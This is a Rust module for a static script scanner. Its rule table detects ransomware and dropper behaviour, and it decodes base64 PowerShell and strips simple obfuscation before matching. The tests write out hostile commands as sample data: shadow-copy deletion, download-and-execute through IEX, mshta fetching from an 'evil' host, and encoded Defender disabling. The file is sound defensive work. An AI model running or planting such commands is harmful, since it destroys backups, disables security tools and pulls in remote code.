//! Static behaviour rules for scripts and shortcuts (.ps1 .bat .cmd .vbs .js .hta .wsf .lnk ...): the patterns
//! commodity malware and ransomware droppers use. Encoded PowerShell (-EncodedCommand / FromBase64String) is
//! decoded and checked too, so the obfuscation layer doesn't hide the payload.

pub const SCRIPT_EXT: &[&str] = &[".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".lnk", ".url", ".scr"];

/// (rule name, is threat, all of these must appear) — matched on lowercased text.
const RULES: &[(&str, bool, &[&str])] = &[
    ("Deletes shadow copies (ransomware)", true, &["vssadmin", "delete", "shadows"]),
    ("Deletes shadow copies (ransomware)", true, &["shadowcopy", "delete"]),
    ("Disables Windows recovery (ransomware)", true, &["bcdedit", "recoveryenabled", "no"]),
    ("Turns off Microsoft Defender", true, &["set-mppreference", "disablerealtimemonitoring"]),
    ("Adds a Microsoft Defender exclusion", true, &["add-mppreference", "exclusion"]),
    ("AMSI bypass", true, &["amsiutils", "amsiinitfailed"]),
    ("AMSI bypass", true, &["amsiscanbuffer", "virtualprotect"]),
    ("Downloads and runs code", true, &["downloadstring", "iex"]),
    ("Downloads and runs code", true, &["downloadstring", "invoke-expression"]),
    ("Downloads and runs code", false, &["downloadfile", "start-process"]),
    ("Downloads and runs code", false, &["invoke-webrequest", "start-process"]),
    ("Downloads and runs code", false, &["bitsadmin", "/transfer"]),
    ("Downloads and runs code", false, &["certutil", "-urlcache"]),
    ("Runs a remote script with mshta", true, &["mshta", "http"]),
    ("Runs a remote script with regsvr32", true, &["regsvr32", "/i:http"]),
    ("Hidden PowerShell window", false, &["powershell", "-w", "hidden"]),
    ("Hidden PowerShell window", false, &["powershell", "windowstyle", "hidden"]),
    ("Clears Windows event logs", true, &["wevtutil", " cl "]),
];

fn base64(s: &str) -> Option<Vec<u8>> {
    let val = |c: u8| match c {
        b'A'..=b'Z' => Some(c - b'A'), b'a'..=b'z' => Some(c - b'a' + 26), b'0'..=b'9' => Some(c - b'0' + 52),
        b'+' => Some(62), b'/' => Some(63), _ => None,
    };
    let (mut out, mut acc, mut bits) = (vec![], 0u32, 0);
    for c in s.bytes().take_while(|&c| c != b'=') {
        acc = acc << 6 | val(c)? as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// Text view of a script: UTF-16 (.lnk, some .ps1) becomes plain by dropping NUL bytes; lowercased.
fn text(data: &[u8]) -> String {
    data.iter().filter(|&&b| b != 0).map(|&b| (b as char).to_ascii_lowercase()).collect()
}

/// Undoes the cheap tricks that break up keywords: PowerShell backticks (Do`wnl`oad), cmd carets (p^ower^shell)
/// and string concatenation ('Down'+'loadString', "Down" + "loadString").
fn deobfuscate(t: &str) -> String {
    let mut out = t.replace(['`', '^'], "");
    for q in ['\'', '"'] {
        for glue in ["+", " +", "+ ", " + "] {
            out = out.replace(&format!("{q}{glue}{q}"), "");
        }
    }
    out
}

/// PowerShell payloads hidden as base64: `-enc <b64>`, `-e <b64>`, `-encodedcommand <b64>`, FromBase64String('<b64>').
fn decoded_payloads(original: &[u8]) -> Vec<String> {
    let raw: String = original.iter().filter(|&&b| b != 0).map(|&b| b as char).collect(); // base64 is case-sensitive
    let lower = raw.to_ascii_lowercase();
    let mut out = vec![];
    for key in [" -enc ", " -e ", " -encodedcommand ", " -ec ", "frombase64string('", "frombase64string(\""] {
        let mut from = 0;
        while let Some(i) = lower[from..].find(key) {
            let start = from + i + key.len();
            let b64: String = raw[start..].chars().take_while(|c| c.is_ascii_alphanumeric() || "+/=".contains(*c)).collect();
            if b64.len() >= 16 {
                if let Some(bytes) = base64(&b64) {
                    out.push(text(&bytes)); // -enc is UTF-16LE; text() handles both
                }
            }
            from = start;
        }
    }
    out
}

/// All needles within 200 characters of an occurrence of the first: one command, not words scattered
/// across a big file.
fn near(t: &str, needles: &[&str]) -> bool {
    let fit = |mut i: usize| { while !t.is_char_boundary(i) { i -= 1 } i };
    t.match_indices(needles[0]).any(|(i, _)| {
        let window = &t[fit(i.saturating_sub(200))..fit((i + 200).min(t.len()))];
        needles[1..].iter().all(|n| window.contains(n))
    })
}

/// Findings for a script's content: "Script: <rule>" (threat) or "Suspicious script: <rule>".
pub fn check(data: &[u8]) -> Vec<String> {
    let plain = text(data);
    let mut texts = vec![plain.clone()];
    let decoded = decoded_payloads(data);
    let encoded = !decoded.is_empty();
    texts.extend(decoded);
    let clear: Vec<String> = texts.iter().map(|t| deobfuscate(t)).filter(|c| !texts.contains(c)).collect();
    let obfuscated = !clear.is_empty();
    texts.extend(clear);
    let mut hits: Vec<String> = vec![];
    for t in &texts {
        for (name, threat, needles) in RULES {
            if near(t, needles) {
                let h = if *threat { format!("Script: {name}") } else { format!("Suspicious script: {name}") };
                if !hits.contains(&h) {
                    hits.push(h);
                }
            }
        }
    }
    if encoded {
        hits.push("Suspicious script: Encoded PowerShell command".into());
    }
    // a rule that only matches after undoing the tricks means someone hid it on purpose
    if obfuscated && !hits.is_empty() && RULES.iter().all(|(_, _, n)| !near(&plain, n)) && !encoded {
        hits.push("Suspicious script: Obfuscated command".into());
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn b64(bytes: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        bytes.chunks(3).map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(|i| if i <= c.len() { T[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
        }).collect()
    }

    #[test]
    fn plain_rules() {
        assert_eq!(check(b"vssadmin.exe Delete Shadows /All /Quiet"), ["Script: Deletes shadow copies (ransomware)"]);
        assert_eq!(check(b"IEX (New-Object Net.WebClient).DownloadString('http://x/a')"), ["Script: Downloads and runs code"]);
        assert!(check(b"Write-Host 'hello'; Get-ChildItem").is_empty());
        assert!(check(b"@echo off\r\ncopy a b\r\n").is_empty());
    }

    #[test]
    fn obfuscation_undone() {
        assert_eq!(check(b"IEX (New-Object Net.WebClient).('Down'+'loadString')('http://x')"),
                   ["Script: Downloads and runs code", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"v^s^s^a^d^m^i^n delete shadows /all"),
                   ["Script: Deletes shadow copies (ransomware)", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"Set-MpPref`erence -Disable`RealtimeMonitoring 1"),
                   ["Script: Turns off Microsoft Defender", "Suspicious script: Obfuscated command"]);
        assert!(check(b"$a = 'x' + 'y'; Write-Host $a").is_empty());
    }

    #[test]
    fn utf16_shortcut_text() {
        let lnk: Vec<u8> = "mshta http://evil/x.hta".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert_eq!(check(&lnk), ["Script: Runs a remote script with mshta"]);
    }

    #[test]
    fn encoded_powershell_is_decoded() {
        let payload: Vec<u8> = "Set-MpPreference -DisableRealtimeMonitoring $true".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let cmd = format!("powershell.exe -NoP -enc {}", b64(&payload));
        assert_eq!(check(cmd.as_bytes()), ["Script: Turns off Microsoft Defender", "Suspicious script: Encoded PowerShell command"]);
        assert_eq!(base64("aGVsbG8=").unwrap(), b"hello");
    }
}
